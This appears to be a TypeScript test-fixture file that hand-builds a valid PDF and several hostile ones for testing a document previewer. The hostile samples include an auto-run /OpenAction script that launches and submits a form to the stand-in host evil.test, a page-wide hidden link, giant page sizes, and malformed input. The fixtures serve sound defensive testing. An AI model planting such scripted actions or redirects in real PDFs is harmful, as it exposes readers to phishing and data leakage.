// Small PDFs made by hand for the preview tests: a good one, and hostile ones. Nothing here is valid enough to need a library.

export interface PdfOptions {
  pages?: number
  /** Text lines on each page (a page number is added when there are several pages). */
  text?: string[]
  mediabox?: string
  /** Extra entries of the catalog, for example an /OpenAction. */
  catalog?: string
  /** Extra entries of each page, for example /Annots. */
  page?: string
}

/** A PDF with correct offsets. */
export function makePdf({ pages = 1, text = ['Hello PDF'], mediabox = '0 0 612 792', catalog = '', page = '' }: PdfOptions = {}): Uint8Array {
  const objs: string[] = []
  const kids: string[] = []
  objs[1] = `<< /Type /Catalog /Pages 2 0 R ${catalog} >>`
  objs[3] = '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>'
  for (let i = 0; i < pages; i++) {
    const po = 4 + i * 2
    kids.push(`${po} 0 R`)
    const lines = text.map((t, j) => `${j ? '0 -30 Td ' : ''}(${t}${pages > 1 ? ` p${i + 1}` : ''}) Tj`).join(' ')
    const body = `BT /F1 24 Tf 72 700 Td ${lines} ET`
    objs[po] = `<< /Type /Page /Parent 2 0 R /MediaBox [${mediabox}] /Contents ${po + 1} 0 R /Resources << /Font << /F1 3 0 R >> >> ${page} >>`
    objs[po + 1] = `<< /Length ${body.length} >>\nstream\n${body}\nendstream`
  }
  objs[2] = `<< /Type /Pages /Kids [${kids.join(' ')}] /Count ${pages} >>`
  let out = '%PDF-1.4\n'
  const offsets: number[] = []
  for (let i = 1; i < objs.length; i++) {
    offsets[i] = out.length
    out += `${i} 0 obj\n${objs[i]}\nendobj\n`
  }
  const xref = out.length
  out += `xref\n0 ${objs.length}\n0000000000 65535 f \n${offsets.slice(1).map((o) => `${String(o).padStart(10, '0')} 00000 n \n`).join('')}`
  out += `trailer\n<< /Size ${objs.length} /Root 1 0 R >>\nstartxref\n${xref}\n%%EOF\n`
  return Uint8Array.from(out, (c) => c.charCodeAt(0))
}

/** JavaScript in the document: run on open, and tries to send the reader somewhere and to post a form. */
export const withJavaScript = () =>
  makePdf({
    text: ['Script canary'],
    catalog: '/OpenAction << /S /JavaScript /JS (app.alert\\("canary"\\); app.launchURL\\("http://evil.test/js", true\\); this.submitForm\\("http://evil.test/form"\\);) >>',
    page: '/AA << /O << /S /JavaScript /JS (app.alert\\("page"\\);) >> >>',
  })

/** A link to another site, on the whole top of the page. */
export const withLink = () =>
  makePdf({
    text: ['Link canary http://evil.test/visible'],
    page: '/Annots [ << /Type /Annot /Subtype /Link /Rect [0 0 612 792] /Border [0 0 0] /A << /S /URI /URI (http://evil.test/link) >> >> ]',
  })

export const malformed = () => Uint8Array.from('%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Pages 99 0 R >>\nendobj\ntrailer\n<< /Root 1 0 R >>\nstartxref\n12345\n%%EOF\n', (c) => c.charCodeAt(0))
export const notAPdf = () => new TextEncoder().encode('MZ\x90\x00 this is a program, not a PDF')
export const empty = () => new Uint8Array(0)

/** Page sizes that would make enormous canvases, and a great many pages. */
export const hugePages = () => makePdf({ pages: 4, text: ['Huge'], mediabox: '0 0 14400 14400' })
export const absurdPage = () => makePdf({ pages: 1, text: ['Absurd'], mediabox: '0 0 200000 200000' })
export const manyPages = (n: number) => makePdf({ pages: n, text: ['Many'], mediabox: '0 0 200 200' })
